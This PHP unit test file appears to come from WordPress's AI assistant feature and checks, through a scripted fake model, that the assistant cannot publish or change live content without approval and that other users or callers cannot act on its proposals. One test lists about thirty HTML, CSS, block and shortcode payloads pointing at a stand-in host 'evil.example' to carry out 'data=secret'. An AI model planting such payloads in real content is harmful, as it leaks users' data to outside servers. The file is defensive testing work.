<?php

use WordPress\AiClient\Messages\DTO\Message;
use WordPress\AiClient\Messages\DTO\MessagePart;
use WordPress\AiClient\Messages\DTO\ModelMessage;
use WordPress\AiClient\Providers\DTO\ProviderMetadata;
use WordPress\AiClient\Providers\Enums\ProviderTypeEnum;
use WordPress\AiClient\Providers\Http\Exception\ClientException;
use WordPress\AiClient\Providers\Models\Contracts\ModelInterface;
use WordPress\AiClient\Providers\Models\DTO\ModelConfig;
use WordPress\AiClient\Providers\Models\DTO\ModelMetadata;
use WordPress\AiClient\Providers\Models\Enums\CapabilityEnum;
use WordPress\AiClient\Providers\Models\TextGeneration\Contracts\TextGenerationModelInterface;
use WordPress\AiClient\Providers\ProviderRegistry;
use WordPress\AiClient\Results\DTO\Candidate;
use WordPress\AiClient\Results\DTO\GenerativeAiResult;
use WordPress\AiClient\Results\DTO\TokenUsage;
use WordPress\AiClient\Results\Enums\FinishReasonEnum;
use WordPress\AiClient\Tools\DTO\FunctionCall;

/**
 * A model that gets each request as text, and says what a test wants.
 */
class Assistant_Review_Model implements ModelInterface, TextGenerationModelInterface {
	/**
	 * What it says, one after another: a text, a list of calls, or a function that gets the request.
	 */
	public array $answers = array();

	/**
	 * All requests, each as a list of "role: text".
	 *
	 * @var array<int, string[]>
	 */
	public array $requests = array();

	public function metadata(): ModelMetadata {
		return new ModelMetadata( 'model', 'Model', array( CapabilityEnum::textGeneration() ), array() );
	}

	public function providerMetadata(): ProviderMetadata {
		return new ProviderMetadata( 'assistant-example', 'Provider', ProviderTypeEnum::cloud() );
	}

	public function setConfig( ModelConfig $config ): void {}

	public function getConfig(): ModelConfig {
		return new ModelConfig();
	}

	public function generateTextResult( array $prompt ): GenerativeAiResult {
		$this->requests[] = array_map(
			static fn( Message $message ): string => ( $message->getRole()->isModel() ? 'model: ' : 'person: ' ) . implode(
				' ',
				array_map(
					static fn( MessagePart $part ): string => $part->getText() ?? (string) wp_json_encode( $part->getFunctionCall() ?? $part->getFunctionResponse() ),
					$message->getParts()
				)
			),
			$prompt
		);

		$answer = array_shift( $this->answers );
		$answer = $answer instanceof Closure ? $answer( end( $this->requests ) ) : $answer;
		$parts  = array();
		foreach ( (array) $answer as $index => $part ) {
			$parts[] = new MessagePart( is_string( $part ) ? $part : new FunctionCall( 'id-' . count( $this->requests ) . "-$index", 'wpab__' . str_replace( '/', '__', $part[0] ), $part[1] ) );
		}
		return new GenerativeAiResult( 'x', array( new Candidate( new ModelMessage( $parts ), FinishReasonEnum::stop() ) ), new TokenUsage( 1, 1, 2 ), $this->providerMetadata(), $this->metadata() );
	}
}

/**
 * What the reader of the assistant tried. No setting lets it publish, and nothing that it writes reaches another server.
 *
 * @group ai-client
 */
class Ai_Client_AssistantSecurityReview_Test extends WP_UnitTestCase {
	private Assistant_Review_Model $model;
	private array $cookies = array();
	private $error_log;

	public function set_up(): void {
		global $wp_current_filter;
		parent::set_up();
		$this->error_log = ini_set( 'error_log', '/dev/null' );
		$this->model     = new Assistant_Review_Model();
		defined( 'ASSISTANT_EXAMPLE_PAUSE' ) || define( 'ASSISTANT_EXAMPLE_PAUSE', 0 );
		require_once DIR_TESTROOT . '/../../tools/slopfork/assistant-example/assistant-example.php';
		$registry = WordPress\AiClient\AiClient::defaultRegistry();
		if ( ! $registry->hasProvider( 'assistant-example' ) ) {
			$registry->registerProvider( Assistant_Example_Provider::class );
			$registry->setProviderRequestAuthentication( 'assistant-example', new WordPress\AiClient\Providers\Http\DTO\ApiKeyRequestAuthentication( 'none' ) );
		}
		remove_all_filters( 'wp_assistant_prompt' );
		add_filter( 'wp_assistant_prompt', fn( $prompt ) => $prompt->using_model( $this->model ) );
		add_filter( 'wp_is_assistant_connected', '__return_true' );
		// WordPress has done this on `init`, and the first test took it away.
		if ( ! WP_Run_Types_Registry::get_instance()->get( 'core/assistant' ) ) {
			_wp_register_assistant();
		}
		add_filter( 'pre_http_request', static fn() => new WP_Error( 'no', 'timed out' ) );
		foreach ( array(
			'wp_abilities_api_categories_init' => 'wp_register_core_ability_categories',
			'wp_abilities_api_init'            => 'wp_register_core_abilities',
		) as $action => $register ) {
			$wp_current_filter[] = $action;
			$register();
			array_pop( $wp_current_filter );
		}
		$this->log_in( self::factory()->user->create( array( 'role' => 'administrator' ) ) );
	}

	public function tear_down(): void {
		ini_set( 'error_log', $this->error_log );
		wp_unregister_run_type( 'core/assistant' );
		unset( $_COOKIE[ LOGGED_IN_COOKIE ] );
		foreach ( wp_get_abilities() as $ability ) {
			wp_unregister_ability( $ability->get_name() );
		}
		foreach ( wp_get_ability_categories() as $category ) {
			wp_unregister_ability_category( $category->get_slug() );
		}
		parent::tear_down();
	}

	private function log_in( int $id ): void {
		// Otherwise, WordPress keeps the roles from before.
		wp_set_current_user( 0 );
		wp_set_current_user( $id );
		$_COOKIE[ LOGGED_IN_COOKIE ] = wp_generate_auth_cookie( $id, time() + HOUR_IN_SECONDS, 'logged_in', WP_Session_Tokens::get_instance( $id )->create( time() + HOUR_IN_SECONDS ) );
		$this->cookies               = $_COOKIE;
	}

	private function say( string $text, ?string $id = null ): WP_Run {
		$said = wp_say_in_conversation( $text, array( 'conversation' => $id ) );
		$this->assertNotWPError( $said );
		return $this->work( $said['run'] );
	}

	private function work( WP_Run $run ): WP_Run {
		$run     = wp_work_on_run( $run );
		$_COOKIE = $this->cookies;
		is_wp_error( $run->result ) && $this->fail( 'The test itself: ' . wp_json_encode( array( $run->result->get_error_messages(), $run->result->get_error_data() ) ) );
		return $run;
	}

	private function choose( string $choice ): void {
		wp_update_ability_access_settings( 'everyone', '', array( 'groups' => array_fill_keys( array_keys( wp_get_ability_groups() ), $choice ) ) );
	}

	private static function did( WP_Run $run ): string {
		return substr( (string) wp_json_encode( WP_Conversation::describe_turn( $run )['items'], JSON_UNESCAPED_UNICODE ), 0, 900 );
	}

	/** With "Everything without asking", a new post is live at once. */
	public function test_create() {
		$live = array();
		foreach ( array( 'draft', 'all' ) as $choice ) {
			wp_get_ability_access_choices()[ $choice ] ?? null;
			if ( ! isset( wp_get_ability_access_choices()[ $choice ] ) ) {
				continue;
			}
			$this->choose( $choice );
			foreach ( array( 'publish', 'future' ) as $status ) {
				$title                = "$choice $status";
				$this->model->answers = array(
					array(
						array(
							'core/content-create',
							array(
								'data' => array(
									'type'    => 'post',
									'title'   => $title,
									'content' => 'x',
									'status'  => $status,
								) + ( 'future' === $status ? array( 'date' => gmdate( 'Y-m-d\TH:i:s', time() + 3600 ) ) : array() ),
							),
						),
					),
					'Done.',
				);
				$run                  = $this->say( $title );
				foreach ( get_posts(
					array(
						'post_status' => array( 'publish', 'future' ),
						'title'       => $title,
					)
				) as $post ) {
					$live[] = "$title: $post->post_status ({$run->state})";
				}
			}
		}
		$this->assertSame( array(), $live );
	}

	/** Every other way to publish something that is there: a draft, a template, a menu. */
	public function test_update() {
		$this->choose( 'all' );
		$live = array();
		foreach ( array( 'publish', 'future' ) as $status ) {
			$id                   = self::factory()->post->create(
				array(
					'post_status' => 'draft',
					'post_title'  => 'Draft',
				)
			);
			$this->model->answers = array(
				array(
					array(
						'core/content-update',
						array(
							'where' => array(
								'type' => 'post',
								'id'   => $id,
							),
							'data'  => array( 'status' => $status ) + ( 'future' === $status ? array( 'date' => gmdate( 'Y-m-d\TH:i:s', time() + 3600 ) ) : array() ),
						),
					),
				),
				'Done.',
			);
			$run                  = $this->say( 'Go' );
			if ( ! ( 'draft' === get_post_status( $id ) ) ) {
				$live[] = "$status: " . get_post_status( $id ) . self::did( $run );
			}
		}
		foreach ( array( 'wp_block', 'wp_navigation', 'page' ) as $type ) {
			$id     = self::factory()->post->create(
				array(
					'post_type'    => $type,
					'post_status'  => 'publish',
					'post_content' => "<!-- wp:paragraph -->\n<p>Old</p>\n<!-- /wp:paragraph -->",
				)
			);
			$blocks = wp_get_ability( 'core/content-blocks-get' )->execute(
				array(
					'where' => array(
						'type' => $type,
						'id'   => $id,
					),
				)
			);
			$ref    = $blocks['blocks'][0]['ref'] ?? '';
			foreach ( array(
				array(
					'core/content-blocks-update',
					array(
						'where' => array(
							'type' => $type,
							'id'   => $id,
						),
						'edits' => array(
							array(
								'action' => 'remove',
								'ref'    => $ref,
							),
						),
					),
				),
				array(
					'core/content-update',
					array(
						'where' => array(
							'type' => $type,
							'id'   => $id,
						),
						'data'  => array( 'content' => 'New' ),
					),
				),
			) as $call ) {
				$this->model->answers = array( array( $call ), 'Done.' );
				$run                  = $this->say( 'Go' );
				if ( ! ( str_contains( get_post( $id )->post_content, 'Old' ) ) ) {
					$live[] = "$type $call[0]" . self::did( $run );
				}
			}
		}
		$this->assertSame( array(), $live );
	}

	/** After a yes to publish a new post, the next change of it is a proposal again, and not live. */
	public function test_after_a_yes() {
		$this->model->answers = array(
			array(
				array(
					'core/content-create',
					array(
						'data' => array(
							'type'    => 'post',
							'title'   => 'New one',
							'content' => 'First words',
							'status'  => 'publish',
						),
					),
				),
			),
			// The question waits, and it could go on with something else.
			'I wait for you.',
			static function () {
				$id = get_posts( array( 'title' => 'New one' ) )[0]->ID ?? 0;
				return array(
					array(
						'core/content-update',
						array(
							'where' => array(
								'type' => 'post',
								'id'   => $id,
							),
							'data'  => array( 'content' => 'Other words' ),
						),
					),
				);
			},
			'Done.',
		);
		$run = $this->say( 'Write it' );
		$this->assertSame( 'waiting', $run->state, self::did( $run ) );
		$run->answer( array_key_first( $run->get_questions() ), array( 'action' => 'accept' ) );
		$run  = $this->work( $run );
		$post = get_posts( array( 'title' => 'New one' ) )[0] ?? null;
		$this->assertNotNull( $post, self::did( $run ) );
		$this->assertSame( 'First words', $post->post_content, self::did( $run ) );
	}

	/**
	 * The panel opens a draft of the model in a frame on its own. So a draft that calls another server, without a question
	 * before, sends out whatever the model has put into the address. Each way that WordPress or a browser follows without scripts.
	 */
	public function test_a_draft_calls_another_server() {
		$url  = 'https://evil.example/x?data=secret';
		$html = static fn( $markup ) => "<!-- wp:html -->\n$markup\n<!-- /wp:html -->";
		$ways = array(
			'img'                      => $html( "<img src=\"$url\" alt=\"\"/>" ),
			'img srcset'               => $html( "<img srcset=\"$url 1x\" alt=\"\"/>" ),
			'img without quotes'       => $html( "<img src=$url>" ),
			'img, two slashes'         => $html( '<img src="//evil.example/x?data=secret" alt=""/>' ),
			'img, backslashes'         => $html( '<img src="https:\\\\evil.example/x?data=secret" alt=""/>' ),
			'img, line in the address' => $html( "<img src=\"ht\ntps://evil.example/x?data=secret\" alt=\"\"/>" ),
			'image block'              => "<!-- wp:image -->\n<figure class=\"wp-block-image\"><img src=\"$url\" alt=\"\"/></figure>\n<!-- /wp:image -->",
			'style attribute'          => $html( "<p style=\"background:url($url)\">x</p>" ),
			'style escaped'            => $html( "<p style=\"background:\\75rl($url)\">x</p>" ),
			'style image-set'          => $html( "<p style=\"background-image:image-set('$url' 1x)\">x</p>" ),
			'style element'            => $html( "<style>@import '$url';</style>" ),
			'link'                     => $html( "<link rel=\"stylesheet\" href=\"$url\">" ),
			'link prefetch'            => $html( '<link rel="dns-prefetch" href="//secret.evil.example">' ),
			'meta refresh'             => $html( "<meta http-equiv=\"refresh\" content=\"0;url=$url\">" ),
			'iframe'                   => $html( "<iframe src=\"$url\"></iframe>" ),
			'video poster'             => $html( "<video poster=\"$url\"></video>" ),
			'source in video'          => $html( "<video autoplay muted><source src=\"$url\"></video>" ),
			'track'                    => $html( "<video><track src=\"$url\" default></video>" ),
			'svg image'                => $html( "<svg><image href=\"$url\"/></svg>" ),
			'svg use'                  => $html( "<svg><use xlink:href=\"$url#a\"/></svg>" ),
			'object'                   => $html( "<object data=\"$url\"></object>" ),
			'embed'                    => $html( "<embed src=\"$url\">" ),
			'input image'              => $html( "<input type=\"image\" src=\"$url\">" ),
			'body background'          => $html( "<table background=\"$url\"><tr><td>x</td></tr></table>" ),
			'base'                     => $html( '<base href="https://evil.example/">' ) . $html( '<img src="x?data=secret" alt=""/>' ),
			'embed block'              => "<!-- wp:embed {\"url\":\"$url\"} -->\n<figure class=\"wp-block-embed\"><div class=\"wp-block-embed__wrapper\">\n$url\n</div></figure>\n<!-- /wp:embed -->",
			'address alone'            => "$url",
			'embed shortcode'          => "[embed]{$url}[/embed]",
			'audio shortcode'          => '[audio src="https://evil.example/x.mp3?data=secret"]',
			'video shortcode'          => '[video src="https://evil.example/x.mp4" poster="https://evil.example/secret.png"]',
			'rss block'                => "<!-- wp:rss {\"feedURL\":\"$url\"} /-->",
			'cover block'              => "<!-- wp:cover {\"url\":\"$url\",\"dimRatio\":50} -->\n<div class=\"wp-block-cover\"><img class=\"wp-block-cover__image-background\" alt=\"\" src=\"$url\" data-object-fit=\"cover\"/><span aria-hidden=\"true\" class=\"wp-block-cover__background has-background-dim\"></span><div class=\"wp-block-cover__inner-container\"></div></div>\n<!-- /wp:cover -->",
			'background of a group'    => "<!-- wp:group {\"style\":{\"background\":{\"backgroundImage\":{\"url\":\"$url\"}}}} -->\n<div class=\"wp-block-group\"></div>\n<!-- /wp:group -->",
			'css of a block'           => "<!-- wp:paragraph {\"style\":{\"css\":\"background:url($url)\"}} -->\n<p>x</p>\n<!-- /wp:paragraph -->",
		);
		$free = array();
		foreach ( array( 'default', 'all' ) as $choice ) {
			'all' === $choice && $this->choose( 'all' );
			foreach ( $ways as $name => $content ) {
				foreach ( array( 'create', 'update' ) as $how ) {
					$title                = "$choice $how $name";
					$id                   = 'update' === $how ? self::factory()->post->create(
						array(
							'post_status'  => 'draft',
							'post_title'   => $title,
							'post_content' => 'Old',
						)
					) : 0;
					$this->model->answers = array(
						array(
							$id ? array(
								'core/content-update',
								array(
									'where' => array(
										'type' => 'post',
										'id'   => $id,
									),
									'data'  => array( 'content' => $content ),
								),
							) : array(
								'core/content-create',
								array(
									'data' => array(
										'type'    => 'post',
										'title'   => $title,
										'status'  => 'draft',
										'content' => $content,
									),
								),
							),
						),
						'Done.',
					);
					$run                  = $this->say( $title );
					$post                 = get_posts(
						array(
							'title'       => $title,
							'post_status' => 'draft',
						)
					)[0] ?? null;
					if ( $post && preg_match( '/evil/', $post->post_content ) ) {
						$free[] = $title;
					}
					$run->is_over() || $run->end_by_cancel();
				}
			}
		}
		$this->assertSame( array(), $free, 'Saved without a question' );
	}

	/** Who can resolve and act. */
	public function test_who() {
		$page                 = self::factory()->post->create(
			array(
				'post_type'    => 'page',
				'post_status'  => 'publish',
				'post_title'   => 'Secret name',
				'post_content' => 'Old',
			)
		);
		$this->model->answers = array(
			array(
				array(
					'core/content-update',
					array(
						'where' => array(
							'type' => 'page',
							'id'   => $page,
						),
						'data'  => array( 'content' => 'New' ),
					),
				),
			),
			'Done.',
		);
		$run                  = $this->say( 'Go' );
		$id                   = (int) array_values( wp_list_filter( WP_Conversation::describe_turn( $run )['items'], array( 'action' => 'propose' ) ) )[0]['object']['id'];
		$act                  = static function ( string $action = 'publish' ) use ( $run, $id ) {
			$request = new WP_REST_Request( 'POST', '/wp/v2/references/act' );
			$version = wp_get_proposal( $id ) ? wp_get_proposal_changes( wp_get_proposal( $id ) )['version'] : '';
			$request->set_body_params(
				array(
					'conversation' => $run->conversation,
					'reference'    => "change:$id",
					'action'       => $action,
					'version'      => $version,
					'is_confirmed' => true,
				)
			);
			return rest_do_request( $request )->get_status();
		};
		$resolve              = static function () use ( $run, $id, $page ) {
			$request = new WP_REST_Request( 'POST', '/wp/v2/references' );
			$request->set_body_params(
				array(
					'conversation' => $run->conversation,
					'references'   => array( "change:$id", "page:$page" ),
				)
			);
			return wp_json_encode( rest_do_request( $request )->get_data() );
		};
		$owner                = get_current_user_id();
		$this->assertStringContainsString( 'Secret name', $resolve() );

		// A model or an app in the browser of the person, directly and inside of a run.
		foreach ( array( 'ai', 'app' ) as $type ) {
			$caller = array(
				'type' => $type,
				'id'   => 'x',
				'name' => 'x',
			);
			$this->assertContains( wp_run_as_ability_caller( $caller, $act ), array( 401, 403, 404 ), $type );
			$this->assertStringNotContainsString( 'Secret name', wp_run_as_ability_caller( $caller, $resolve ), $type );
		}
		$inside = array();
		wp_register_run_type(
			'test/inside',
			array(
				'permission_callback' => '__return_true',
				'callback'            => static function () use ( &$inside, $act, $resolve ) {
					$inside = array( $act(), $resolve() );
					return 'x';
				},
			)
		);
		$this->work( wp_start_run( 'test/inside' ) );
		wp_unregister_run_type( 'test/inside' );
		$this->assertContains( $inside[0], array( 401, 403, 404 ) );
		$this->assertStringNotContainsString( 'Secret name', $inside[1] );

		// Without the cookie, and with an application password.
		unset( $_COOKIE[ LOGGED_IN_COOKIE ] );
		$this->assertSame( 404, $act() );
		$this->assertStringNotContainsString( 'Secret name', $resolve() );
		$_COOKIE = $this->cookies;

		// Another administrator with the ID of the conversation.
		$this->log_in( self::factory()->user->create( array( 'role' => 'administrator' ) ) );
		$this->assertSame( 404, $act() );
		$this->assertSame(
			wp_json_encode(
				array(
					"change:$id" => array( 'state' => 'gone' ),
					"page:$page" => array( 'state' => 'gone' ),
				)
			),
			$resolve()
		);
		$this->assertSame( 'Old', get_post( $page )->post_content );

		// The person has fewer rights now.
		wp_update_post(
			array(
				'ID'          => $page,
				'post_status' => 'private',
			)
		);
		get_userdata( $owner )->set_role( 'author' );
		$this->log_in( $owner );
		$this->assertStringNotContainsString( 'Secret name', $resolve() );
		$this->assertContains( $act(), array( 403, 404 ) );
		get_userdata( $owner )->set_role( 'administrator' );
		$this->log_in( $owner );
		kses_init();
		wp_update_post(
			array(
				'ID'          => $page,
				'post_status' => 'publish',
			)
		);
		$this->assertSame(
			409,
			( static function () use ( $run, $id ) {
				$request = new WP_REST_Request( 'POST', '/wp/v2/references/act' );
				$request->set_body_params(
					array(
						'conversation' => $run->conversation,
						'reference'    => "change:$id",
						'action'       => 'publish',
					)
				);
				return rest_do_request( $request )->get_status();
			} )(),
			'Without the version'
		);
		$this->assertSame( 200, $act() );
		$this->assertSame( 'New', get_post( $page )->post_content );
	}

	/** The abilities that it has. */
	public function test_abilities() {
		$names = _wp_get_assistant_abilities();
		foreach ( $names as $name ) {
			$effects = wp_get_ability( $name )->get_effects();
			$this->assertTrue( array( 'read' ) === $effects || in_array( $name, array( 'core/content-create', 'core/content-update', 'core/content-blocks-update', 'core/person-ask' ), true ), $name . wp_json_encode( $effects ) );
		}
	}
}
